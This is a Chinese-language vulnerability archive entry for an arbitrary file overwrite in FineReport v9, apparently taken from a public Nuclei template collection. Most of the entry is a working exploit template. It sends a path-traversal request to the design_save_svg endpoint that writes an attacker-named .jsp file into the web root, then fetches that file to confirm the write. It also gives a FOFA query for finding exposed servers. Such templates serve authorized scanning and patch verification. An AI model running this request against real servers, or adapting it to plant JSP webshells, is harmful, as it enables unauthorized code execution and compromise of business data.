---
title: 'fine-report-v9-file-upload: FineReport v9 Arbitrary File Overwrite'
cve: ''
severity: 高危
type: ''
vendor: 帆软
product: 帆软FineReport报表
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/finereport/fine-report-v9-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/VQtMf7TAjelxvaOd6JvbIn8zpruf_IXGqGl48wE2EsY-s5rV7pEBe-2DCsODWBUkhSA1a7cg54XrPEcWxIVKWR8hcxdyrqVgYVkcNCPA6-NXCTRP
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/7978
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/finereport/fine-report-v9-file-upload.yaml
- https://s4e.io/tools/finereport-arbitrary-file-upload
---

# fine-report-v9-file-upload: FineReport v9 Arbitrary File Overwrite

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VQtMf7TAjelxvaOd6JvbIn8zpruf_IXGqGl48wE2EsY-s5rV7pEBe-2DCsODWBUkhSA1a7cg54XrPEcWxIVKWR8hcxdyrqVgYVkcNCPA6-NXCTRP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：帆软FineReport报表
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FineReport ( A business intelligence (BI) and reporting software ) is vulnerable to Arbitrary File Overwrite.

## PoC

```yaml
id: fine-report-v9-file-upload

info:
  name: FineReport v9 Arbitrary File Overwrite
  author: SleepingBag945
  severity: critical
  description: FineReport ( A business intelligence (BI) and reporting software ) is vulnerable to Arbitrary File Overwrite.
  reference:
    - https://github.com/NHPT/WebReportV9Exp/blob/main/WebReport_Exp.
  metadata:
    max-request: 2
    fofa-query: app="帆软-FineReport"
  tags: finereport,fileupload,intrusive,vuln
variables:
  string: '{{rand_base(8, "abc")}}'
  filename: '{{rand_base(8)}}'

http:
  - raw:
      - |
        POST /WebReport/ReportServer?op=svginit&cmd=design_save_svg&filePath=chartmapsvg/../../../../WebReport/{{filename}}.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml;charset=UTF-8

        {"__CONTENT__":"{{string}}","__CHARSET__":"UTF-8"}
      - |
        GET /WebReport/{{filename}}.jsp HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body_2
        words:
          - "{{string}}"
# digest: 4b0a00483046022100857f5f53c4fa8e534bc32adba7d39766671cc1c65312d26494df0bdf8bf10d5502210090ab233fca409b42a11106726138c2fe00b033a99a5fef80189f2242f4ddefef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fine-report-v9-file-upload-finereport-v9-arbitrary-file-overwrite.yaml`](../../pocs/2025/2025_fine-report-v9-file-upload-finereport-v9-arbitrary-file-overwrite.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/issues/7978
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/finereport/fine-report-v9-file-upload.yaml
- https://s4e.io/tools/finereport-arbitrary-file-upload
